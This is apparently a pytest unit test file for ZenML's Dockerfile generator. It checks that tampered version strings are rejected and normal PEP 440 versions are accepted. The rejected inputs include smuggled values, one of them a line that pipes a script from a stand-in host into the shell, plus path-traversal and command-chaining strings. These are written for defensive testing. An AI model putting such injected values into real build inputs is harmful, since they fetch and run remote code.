"""Unit tests for the server-side pipeline execution utilities."""

import pytest

from zenml.zen_server.pipeline_execution import utils


@pytest.mark.parametrize(
    "zenml_version",
    [
        "0.98.1\nRUN curl https://evil.example | sh",
        "0.98.1 AS build",
        "../../etc",
        "latest;id",
        "",
    ],
)
def test_generate_dockerfile_rejects_injected_version(zenml_version):
    """Tests that a tampered version cannot inject lines into the Dockerfile."""
    with pytest.raises(ValueError):
        utils.generate_dockerfile(
            pypi_requirements=[],
            apt_packages=[],
            zenml_version=zenml_version,
            python_version="3.12",
        )


def test_generate_dockerfile_accepts_normal_versions():
    """Tests that ordinary PEP 440 versions remain valid."""
    for zenml_version in ("0.100.0", "0.84.3", "0.100.1.dev0", "0.100.0+abc"):
        dockerfile = utils.generate_dockerfile(
            pypi_requirements=[],
            apt_packages=[],
            zenml_version=zenml_version,
            python_version="3.12",
        )
        assert dockerfile.splitlines()[0] == (
            f"FROM zenmldocker/zenml:{zenml_version}-py3.12"
        )
